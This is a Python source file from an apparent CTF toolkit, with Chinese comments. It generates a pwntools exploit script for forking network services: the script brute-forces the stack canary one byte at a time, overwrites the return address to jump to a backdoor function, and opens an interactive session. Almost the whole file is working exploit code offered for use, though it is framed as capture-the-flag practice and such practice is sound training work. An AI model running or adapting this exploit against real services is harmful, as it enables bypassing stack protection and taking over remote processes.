#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""canary_bruteforce.py — fork 服务 Canary 逐字节爆破脚本生成器（pwntools 模板）（CTFkit · Pwn 原创 · 第 20 轮）

只有 fork 出来的子进程共享同一个 canary 时才能逐字节爆破：先覆盖 1 字节试 256 次（\'\\x00\' 是已知首字节），
对了子进程会走到「下一次读入」而不是崩，逐字节拼满 8 字节后接上 ROP 调后门函数。
本工具不跑攻击：生成一份带注释的 pwntools 爆破脚本模板（--host/--port/--fill/--win 填进常量），拿回去按题目提示语微调即可。

用法示例：
    python scripts/pwn/canary_bruteforce.py --host 127.0.0.1 --port 9999 --fill 40 --win win
    python scripts/pwn/canary_bruteforce.py --json
"""
import argparse
import json
import sys

TEMPLATE = r'''#!/usr/bin/env python3
# canary 逐字节爆破（fork 服务专用）：由 CTFkit canary_bruteforce 生成，按题目微调 recvuntil / 后门地址
from pwn import *
context.log_level = 'error'
context.arch = 'amd64'

HOST, PORT = "{host}", {port}
FILL = {fill}            # 到 canary 之前的填充字节数（buffer + saved rbp 之前）
WIN = {win}              # 后门函数地址（PIE 关时是 elf.symbols['{win}']；PIE 开要另想泄露）


def attempt(payload, expect_next_prompt=True):
    p = remote(HOST, PORT)
    p.recvuntil(b'> ')            # ← 按题目改：第一次输入提示
    p.send(payload)
    if not expect_next_prompt:
        return p
    try:
        data = p.recv(timeout=1.0)   # 没崩的话会等下一次输入 / 打印提示
        return p if data else None
    except EOFError:
        return None


def main():
    canary = b'\x00'              # 第一字节固定是 0x00
    while len(canary) < 8:
        for b in range(256):
            cand = bytes([b])
            p = attempt(b'A' * FILL + canary + cand)
            if p is not None:
                canary += cand
                print('[+] byte %d = 0x%02x  canary=%s' % (len(canary) - 1, b, canary.hex()))
                p.close()
                break
        else:
            print('[-] 爆破失败：canary 变了或服务不是 fork（每次连接 canary 随机 → 不能用此法）')
            return
    print('[+] canary = %s' % canary.hex())
    # canary 到手：填 8 字节 canary + 8 字节 saved rbp + ret 到 WIN
    p = remote(HOST, PORT)
    p.recvuntil(b'> ')
    p.send(b'A' * FILL + canary + b'B' * 8 + p64(WIN))
    p.interactive()


if __name__ == '__main__':
    main()
'''


def main():
    ap = argparse.ArgumentParser(description="生成 fork 服务 Canary 逐字节爆破的 pwntools 脚本模板（只生成文本，不发起攻击）",
                                 epilog="示例: canary_bruteforce.py --host 127.0.0.1 --port 9999 --fill 40 --win win --json")
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=9999)
    ap.add_argument("--fill", type=int, default=40, help="到 canary 前的填充字节数（默认 40）")
    ap.add_argument("--win", default="win", help="后门函数名或地址表达式（默认 win）")
    ap.add_argument("--out", default="", help="可选：把脚本写到文件")
    ap.add_argument("--json", action="store_true")
    a = ap.parse_args()

    def fail(msg, code=2):
        print(json.dumps({"ok": False, "error": msg}, ensure_ascii=False) if a.json else "[!] " + msg)
        return code

    if not (0 < a.fill <= 4096):
        return fail("--fill 超出合理范围")
    if not (0 < a.port < 65536):
        return fail("--port 超出范围")
    if not a.win or any(c in a.win for c in "\r\n\"';"):
        return fail("--win 含非法字符（不允许引号/分号/换行，防止注入进生成脚本）")
    script = TEMPLATE.format(host=a.host, port=a.port, fill=a.fill, win=a.win)
    if a.out:
        try:
            with open(a.out, "w", encoding="utf-8") as f:
                f.write(script)
        except OSError as e:
            return fail("写文件失败: %s" % e, 1)
    stats = {"bytes_to_brute": 7, "max_attempts": 7 * 256, "expected_attempts": 7 * 128}
    if a.json:
        payload = {"ok": True, "host": a.host, "port": a.port, "fill": a.fill, "win": a.win, "stats": stats,
                   "wrote": a.out or None, "script": script}
        print(json.dumps(payload, ensure_ascii=False, indent=1))
    else:
        print("[Canary 爆破模板] %s:%d fill=%d win=%s（首字节 \\x00 已知，需爆 7 字节，期望 ~%d 次连接）" % (a.host, a.port, a.fill, a.win, stats["expected_attempts"]))
        if a.out:
            print("  已写到: " + a.out)
        print("  ---- 脚本 ----")
        print(script)
    return 0


if __name__ == "__main__":
    sys.exit(main())